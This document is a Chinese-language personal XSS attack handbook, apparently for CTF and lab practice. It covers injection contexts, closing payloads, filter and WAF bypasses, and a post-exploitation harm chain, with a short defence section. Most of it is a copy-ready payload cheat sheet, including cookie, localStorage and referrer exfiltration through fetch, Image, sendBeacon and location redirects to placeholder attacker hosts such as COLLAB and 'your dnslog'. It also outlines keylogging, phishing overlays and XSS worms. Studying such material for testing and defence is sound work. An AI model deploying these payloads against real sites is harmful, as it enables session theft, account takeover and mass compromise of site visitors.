# XSS 漏洞攻略

v2 · 2026-11-29 ｜ 个人实战版

三型识别 · 上下文闭合 · 五套绕过 · 危害链 · 防御

说明：v1 的口诀、五套战法和三个现场全部保留，只修正了 5 处技术点、补了 7 块内容。

每处改动的原文与理由见附录 A。

## 0. 一句话总纲

一切不看上下文直接丢 payload 的行为，都是耍流氓。

```
找 Source（输入点） → 判 Context（落在什么语法位置） → 构造闭合（在 Context 里越狱） → 撞 Sink（危险函数/输出点）
```

上一版把 Source 和 Context 贴反了。这三个词各管一段，别混：

| 词       | 管什么      | 例子                                                       | 决定什么   |
| ------- | -------- | -------------------------------------------------------- | ------ |
| Source  | 数据从哪来    | ?q= / #hash / Referer / cookie / JSON body / postMessage | 你能不能控  |
| Context | 落在什么语法位置 | 标签之间 / 属性里 / JS 字符串里 / URL 里                             | 你要闭合什么 |
| Sink    | 在哪执行     | innerHTML / document.write / eval / $() / location       | 弹不弹    |

判断方法：输入一串随机字符 8f3a2b，看它出现在哪、周围包着什么符号。周围那些符号，就是你要闭合的东西。

## 1. 三种类型

### 1.1 反射型 Reflected —— 照妖镜

- 特征：服务器把输入原样吐回来，网页源代码里能搜到。
- 能搜到 ≠ 有漏洞。要在源码里分清三种情况：原样回显（能打）、HTML 实体编码了（打不了，除非二次解码）、被截断或替换（另找入口）。
- 打法五步：输入随机数 → 查看网页源代码找回显位置 → 判上下文（引号里？标签间？href？）→ 按闭合表写 payload → 整条 URL 发给受害者。
- 别只盯 ?q=。Referer、User-Agent、X-Forwarded-For、路径段、404 页面都可能是反射点，很多真题的洞在 header 里，不在参数里。

```
http://target/search?q=<img src=x onerror=alert(1)>
```

### 1.2 存储型 Stored —— 地雷战

- 特征：输入进库（评论、昵称、工单、个人简介），谁打开谁中招。
- 打法：判上下文的方式和反射型一样，区别是写进去之后要回到列表页/详情页看渲染结果。
- 为什么更危险：不用骗点击；清理数据库前一直在；一条留言打掉所有访客；能打到管理员，那就是后台。
- 常见坑：写库时过滤、出库时又拼 HTML。过滤点在“写”，漏洞点在“读”，两边都要看。

### 1.3 DOM 型 —— 家贼难防

- 特征：响应源码里搜不到你的输入（hash 型尤其，井号后面的内容根本不发服务器），但 Elements 面板里有。
- 精确一点：hash 型必然搜不到；search 型要看服务端有没有回显。所以“搜不到”不是判据，判据是“前端 JS 把地址栏读进了 sink”。
- 找法：F12 → Sources → 全局搜 innerHTML / document.write / eval / insertAdjacentHTML / $() → 倒推变量从哪来（location.hash / search / referrer / postMessage / localStorage）。
- 神器：Burp 自带的 DOM Invader，自动追 source→sink、标出可污染参数、一键注入 canary。DOM 型别用眼睛翻 JS。

| 常见 source                                 | 常见 sink                                            |
| ----------------------------------------- | -------------------------------------------------- |
| location.search / hash / href / referrer  | innerHTML / outerHTML / insertAdjacentHTML         |
| postMessage 的 event.data                  | document.write / document.writeln                  |
| localStorage / sessionStorage / IndexedDB | eval / Function / setTimeout(字符串)                  |
| 后端写进 data-* 属性的值                          | jQuery $() / .html() / .append() / location.assign |

hash 型怎么打：

```
https://target/#<img src=x onerror=alert(1)>
```

JSON 拼接场景（前端把你的参数拼进 JSON.parse）：

```
\"-alert(1)}//
```

这条的前提是你在双引号字符串里、且反斜杠没被吃掉。先手工验证一次再套，别当万能钥匙。

## 2. 上下文与闭合表（打印出来贴屏幕）

| 落点                  | 先干什么            | payload                               |
| ------------------- | --------------- | ------------------------------------- |
| HTML 标签之间           | 直接造标签           | <img src=x onerror=alert(1)>          |
| 双引号属性内              | 闭引号 → 加事件 → 补引号 | " autofocus onfocus=alert(1) x="      |
| 单引号属性内              | 同上换单引号          | ' autofocus onfocus=alert(1) x='      |
| JS 单引号字符串里          | 闭引号 + 分号 + 注释   | ';alert(1)//                          |
| JS 字符串里但 ; 和 // 被封  | 用算术强制求值         | '-alert(1)-'                          |
| href / src 的 URL 里  | 伪协议             | javascript:alert(1)                   |
| <script> 内部（尖括号没编码） | 先断出去再换标签        | </script><img src=x onerror=alert(1)> |
| <script> 内部（尖括号被编码） | 纯 JS 越狱         | ';alert(1)//                          |

两条铁律：

- 尖括号死，属性活；属性死，JS 活。
- 位置决定闭合方式。同一个 payload 换个位置就失效，那不是 payload 错了，是位置错了。

## 3. 遇到过滤怎么破（五套战法 + 补丁）

### 3.1 黑盒爆破测底线

- Burp Intruder 挂 PortSwigger XSS cheat sheet 的标签字典，先测哪些标签没被杀：<body> <svg> <details> <video> <marquee>。
- 再测冷门事件：onresize / onfocus / onpageshow / ontoggle / onbegin / onpointerover。
- 找到能用的，拼起来。原理是先摸清黑名单，再选武器，别猜。

### 3.2 编码逃逸（关键是想清楚谁在什么时候解码）

| 编码                   | 谁解码、什么时候                 | 什么场合用           |
| -------------------- | ------------------------ | --------------- |
| %3C 单层 URL 编码        | 服务器收参数时解一次               | 尖括号被 WAF 拦      |
| %253C 双重 URL 编码      | 后端解一次后还剩 %3C，前端/二次处理再解一次 | 后端解码两次的场景       |
| &#60; &#x3c; HTML 实体 | 浏览器解析 HTML 时             | 过滤器只查了尖括号字面量    |
| &#106;avascript:     | 浏览器解析 href 时             | javascript 被黑名单 |

- 反斜杠反杀：服务端用 addslashes 把 ' 变成 \'，你输入 \' 会变成 \\' —— 反斜杠被吃掉、引号裸奔。前提是“加反斜杠式”转义，编码式、删除式的都不吃这套。
- 装饰性补充：属性值里 &#x09; &#x0a; 会被当成空白，可以用来分隔属性名。

### 3.3 物理拆墙

- 困在 <script> 里、尖括号没被编码：直接 </script><img src=x onerror=alert(1)>，强行关掉 JS 环境。
- 尖括号被编码时就别想了，这条路直接死，回到上下文里找别的活口。

### 3.4 属性逃逸与伪协议

- 尖括号被过滤但进了 href / src：javascript:alert(1)；被拉黑就 JaVaScRiPt: 或 &#106;avascript:。
- 进了 value="..."：" autofocus onfocus=alert(1) x="，借原本的引号收尾，再补一个引号配平。
- 不可见标签（link 之类）：accesskey 配快捷键能触发，但要人按，实战价值低，报告里注明“需交互”。

### 3.5 冷门标签（WAF 字典里没有的）

```
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<details open ontoggle=alert(1)>
<xss id=x onfocus=alert(1) tabindex=1 autofocus>
<body onpageshow=alert(1)>
```

- 自定义标签那条，上一版漏了 autofocus，没有它不会自己触发，只能人手点。
- 浏览器差异很大：Chrome 不弹不代表靶场环境不弹，但也不代表能用。必须实测，弹过才算数。

### 3.6 算术求值的正确用法

- 适用条件：引号能闭合，但分号 ; 和注释 // 被过滤。
- 原理：var a = ''-alert(1)-''，减号让表达式必须求值。
- 不适用：引号被转义或被编码时，这条路直接死。它不是“绕过所有符号限制”。

## 4. 三个现场

### 4.1 现场一：在 JavaScript 字符串里

- 常规闭合：';alert(1)//
- 分号被禁：'-alert(1)-'  
- 单引号被加斜杠：\';alert(1)//     \'-alert(1)//
- 尖括号没编码时也可以直接砸：</script><img src=x onerror=alert(1)>

### 4.2 现场二：在 HTML 属性里

- href / src：javascript:alert(1)，被拉黑就大小写混淆或实体编码。
- value="..."：" autofocus onfocus=alert(1) x="。
- 不可见标签：accesskey + onclick，需人按快捷键。

### 4.3 现场三：在纯文本 HTML 里

- 如果 < > 被严格编码成 &lt; &gt;，又没有属性、没有 JS 上下文，这条回显点基本是死路。
- 唯一指望：过滤器有缺陷。<<img 绕的是黑名单字符串匹配（过滤器找 <img，你给 <<img），不是“只过滤一次”；也可以试只查小写的 IMG、只查一次的 %3C%3Cimg。
- 正确动作：换一个输入点，别在一棵树上吊死。

## 5. 七个必须记住的坑

- innerHTML / document.write 插入的 <script> 不执行。必须用事件型标签（img onerror、svg onload、body onpageshow）。PortSwigger 第 2、3 关就死在这。
- querySelector 只返回第一个匹配，要全部结果用 querySelectorAll。
- getAttribute('href') 拿原始值，.href 拿绝对 URL。判断伪协议时用 getAttribute。
- HTML 实体 &lt; 是转义，不是编码。解码顺序错一层，payload 就废。
- 属性里 &#x09; &#x0a; 会被当作空白分隔，可以用来分隔属性名。
- mXSS：innerHTML 读写一轮后，浏览器“重排”出来的 HTML 可能和你写的字符串不一样（svg 类最常见）。过滤后还是弹不出，先怀疑它。
- 现代浏览器对 javascript: 在某些上下文有限制（新标签打开时），靶场里用点击链接验证，别只靠自动触发。

## 6. 打进去之后：危害链

alert(1) 只证明“能执行”。真正的报告和利用要往下走：

| 目标           | 手法                                                        | 前提                 |
| ------------ | --------------------------------------------------------- | ------------------ |
| 偷 session    | new Image().src='//你的服务器/?c='+document.cookie             | cookie 没有 HttpOnly |
| 拿 CSRF token | 读页面里的 hidden input / meta                                 | 同源、页面可访问           |
| 以受害者身份发请求    | fetch('/admin/xxx',{method:'POST',credentials:'include'}) | 同源 + 浏览器自动带 cookie |
| 键盘记录         | document.onkeydown 拼起来外带                                  | 页面能长期停留            |
| 钓鱼覆盖层        | 插入全屏 div 伪造登录框                                            | 用户会输密码             |
| 蠕虫           | 用受害者身份再发一条带 payload 的留言                                   | 存储型 + 无 CSRF 防护    |

HttpOnly 的 cookie 用 document.cookie 读不到，但可以借刀杀人：让浏览器自己带着 cookie 发请求（CSRF 式），不需要读到它。

这也是为什么“弹了 alert 但拿不到 flag”很常见：flag 往往在后端，需要你用 XSS 去发请求，而不是读页面。

## 7. 防御五条（写报告用）

1. 输出编码，按上下文来：HTML 实体 / 属性引号编码 / JS 转义 / URL 编码。不是“过滤 <script>”。
2. CSP：default-src 'self'; script-src 'self' —— 注入了也执行不了内联脚本。
3. Cookie：HttpOnly + Secure + SameSite=Lax。
4. 安全 DOM 写法：textContent 代替 innerHTML；必须渲染 HTML 时用 DOMPurify。
5. 依赖与响应头：锁版本 + SRI；X-Frame-Options / X-Content-Type-Options / Referrer-Policy。

## 8. 检测与工具

- Burp Suite：Proxy 看回显，Repeater 手改，Intruder 爆破字典。
- DOM Invader：DOM 型专用，追 source→sink，canary 注入。
- 浏览器：F12 → Sources 全局搜 sink；Elements 看最终 DOM。
- 自动化：XSStrike、dalfox。先手工确认再用工具，工具报的不一定是真的。
- 字典：PortSwigger XSS cheat sheet，按上下文分节看，别整份糊上去。

## 9. 复盘表（每关一行，比再写三千字有用）

| 关卡  | 输入点 | 落点上下文 | 我的 payload | 卡在哪 | 下次先看什么 |
| --- | --- | ----- | ---------- | --- | ------ |
|     |     |       |            |     |        |
|     |     |       |            |     |        |
|     |     |       |            |     |        |
|     |     |       |            |     |        |
|     |     |       |            |     |        |
|     |     |       |            |     |        |
|     |     |       |            |     |        |
|     |     |       |            |     |        |
|     |     |       |            |     |        |

## 10. 神之口诀

- 尖括号死，属性活；属性死，JS 活。
- 位置决定闭合，闭合决定生死。
- 弹窗只是证明，能读到东西才是危害。
- 一条路走死就换输入点，别跟一个参数死磕。

## 附录 A：v1 → v2 修正对照

| 位置    | v1 的写法                          | 问题                   | v2 改成                           |
| ----- | ------------------------------- | -------------------- | ------------------------------- |
| 总纲    | 判上下文（找 Source）                  | Source 和 Context 贴反了 | Source 管输入、Context 管落点、Sink 管执行 |
| 五套战法  | 算术魔法“完美绕过所有符号限制”                | 只适用于引号可用、分号和注释被禁     | 补上适用条件                          |
| 冷门标签  | <xss ... tabindex=1>            | 不会自触发，只能人手点          | 加 autofocus                     |
| 纯文本现场 | <<img 绕“只过滤一次”                  | 实际绕的是黑名单字符串匹配        | 改说法                             |
| DOM 型 | <svg><animatetransform onbegin> | 现代浏览器常不触发            | 换 <animate ... dur=1s>，并要求实测    |

**① 最基本的 3 条（先试这 3 条）**

html

```
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
```

第一条测尖括号有没有被编码；第二条测标签黑名单；第三条测 svg 是否被 ban（常被漏）。

**② HTML 标签之间**

html

```
<details open ontoggle=alert(1)>
<body onpageshow=alert(1)>
<marquee onstart=alert(1)>
<video><source onerror=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
<xss id=x tabindex=1 onfocus=alert(1) autofocus>
```

最后一条**必须有 `autofocus`**，否则它不会自行触发，只能等用户点击。

**③ 引号里的属性**

html

```
" autofocus onfocus=alert(1) x="
' autofocus onfocus=alert(1) x='
```

如果属性值本来没有引号，直接让空格分隔出属性：

html

```
x onmouseover=alert(1)
```

如果是 href、src 属性，则使用伪协议：

html

```
javascript:alert(1)
```

**④ JS 字符串里**

js

```
';alert(1)//
'-alert(1)-'
\';alert(1)//
</script><img src=x onerror=alert(1)>
```

第一条是标准闭合；第二条用于 `;`、`//` 被禁的情况（算术求值）；第三条用于单引号被 `addslashes` 的情况；第四条用于尖括号未编码、可直接跳出 `<script>`。

**⑤ 绕过写法**（同一条 payload 更换写法）

html

```
<img/src=x/onerror=alert(1)>          <!-- 用 / 代替空格 -->
<ScRiPt>alert(1)</ScRiPt>             <!-- 大小写，标签不区分 -->
<scr<script>ipt>alert(1)</scr</script>ipt>   <!-- 双写，绕单次替换 -->
<img src=x onerror=alert&#40;1&#41;>  <!-- 括号被过滤 -->
<svg onload=alert&lpar;1&rpar;>
```

如果 `alert` 被拉黑：

js

```
prompt(1);print();confirm(1)
top['al'+'ert'](1)
window[`al\u0065rt`](1)
```

如果括号被完全过滤：用标签模板调用，反引号也是调用符：

js

```
<script>alert`1`</script>
```

**⑥ 真正拿数据（报告里才有用）**

html

```
<img src=x onerror="new Image().src='//你的dnslog/?c='+document.cookie">
<svg onload="fetch('//你的dnslog/?c='+encodeURIComponent(document.cookie))">
<script>location='//你的dnslog/?'+document.cookie</script>
```

DOM 型不需要访问服务器：

代码块

```
https://target/#<img src=x onerror=alert(1)>
```

**⑦ 特殊容器（先跳出容器再执行）**

html

```
</textarea><img src=x onerror=alert(1)>
</title><img src=x onerror=alert(1)>
</style><img src=x onerror=alert(1)>
```

当输入落在 `<textarea>`、`<title>` 或 `<style>` 里时，标签会被当作纯文本处理，**必须先闭合容器标签**。

**⑧ 长度受限时（越短越好）**

html

```
<svg/onload=alert(1)>
<img src=x onerror=alert(1)>
```

这三个坑值得记住：`<script>` 通过 innerHTML 插入时 **不会执行**（要用事件型标签）；`javascript:` 在新标签页打开时很多浏览器不执行（要点击原页面里的链接）；`<xss>` 这种自定义标签缺少 `autofocus` 就不会自己触发。

Burp Collaborator 的本质是**外带通道**：让目标浏览器主动来连接你，再由你观察“它有没有来、怎么来的”。因此重点在于连接本身，而不在于对方执行了什么命令。按你的用法，最常复制的代码如下：

**① 你那条的简版（最高频，POST 带 cookie）**

html

```
<script>fetch('//COLLAB',{method:'POST',mode:'no-cors',body:document.cookie})</script>
```

`mode:'no-cors'` 不能去掉，否则浏览器会因 CORS 阻挡，你看不到响应；但**请求本身会发出**，Collaborator 仍能收到。

**② 不用 fetch 的写法（兼容老环境，且更短）**

html

```
<script>new Image().src='//COLLAB/?c='+document.cookie</script>
```

适合 `fetch`、`XMLHttpRequest` 被 CSP 或老浏览器挡住的情况。长度受限时优先用这个写法。

**③ 只测“能不能执行”（盲打探测）**

html

```
<img src="//COLLAB/x">
```

这是**最轻的探针**：只有一个 DNS 或 HTTP 请求。如果 Collaborator 只收到 DNS 而无 HTTP，说明它只是“被解析过”（预览、爬虫或邮件客户端抓取）而没有真正执行；这种情况不能算 XSS 成功。

**④ 一次带走全部想要的信息（通用模板）**

html

```
<script>
fetch('//COLLAB/?u='+encodeURIComponent(location.href)
  +'&c='+encodeURIComponent(document.cookie)
  +'&r='+encodeURIComponent(document.referrer)
  +'&l='+encodeURIComponent(JSON.stringify(localStorage)))
</script>
```

改这个模板比记新的 payload 更快：在 URL 后面增加 `&` 参数就行。

**⑤ 绕“长度限制、过滤引号”**

html

```
<script>location='//COLLAB/?'+document.domain</script>
<svg onload="location='//COLLAB/'+document.cookie">
```

推荐用 `location=` 跳转，因为它不用加引号包裹 URL 头，而且比 fetch 短。

**⑥ 不用 script、不用事件（当 JS 完全插不进去时）**

html

```
<img src=//COLLAB/?a=1>
<iframe src=//COLLAB/></iframe>
<link rel=prefetch href=//COLLAB/>
<style>@import '//COLLAB/';</style>
```

这些写法出现在**富文本、Markdown 渲染或邮件正文**里特别常见。即使插不进 JS，只要对方去拉取资源，Collaborator 也能记录到。

**⑦ 用 `sendBeacon`（页面可能马上跳走时不会丢失）**

html

```
<script>navigator.sendBeacon('//COLLAB/',document.cookie)</script>
```

当 `location=` 跳转可能导致请求被取消时，优先用这个。

**⑧ 需要带上 Referer 和完整请求头时**

代码块

```
<img src="//COLLAB/">   → 看 Collaborator 里记录的 Referer / User-Agent / IP
```

DNS 记录里的**子域名可以编码**：`<img src="//d2f3.COLLAB">`，把能塞的信息塞进子域名（长度上限严格）。

**几个实际会遇到的坑**

- **CSP 会拦截外连**：`connect-src` 会挡住 fetch，`img-src` 会挡住图片。如果全部被拦截，就只剩**纯 DNS** 这一条路，但前提是图片能加载到外部域名；`<img>` 也受 img-src 限制，因此 CSP 较严时基本只能靠“同站内跳转”，不要指望 Collaborator。
- **“只收到 DNS”不等于执行**：先看有没有 HTTP 请求、来源 IP 是否是受害者，以及请求时间是否对得上。
- **HTTPS 页面外连 HTTP** 会被混合内容拦截，所以 Collaborator 一律用 `//` 开头（跟随协议）。
- **缓存**：同一个 `<img src>` 重复出现会被浏览器缓存，导致第二次看不到请求；加随机串 `?t=123`。
- **长度紧张**时把 `document.cookie` 缩成 `document['coo'+'kie']` 反而更长，不如换成 `location='//COLLAB/?'+document.cookie`。
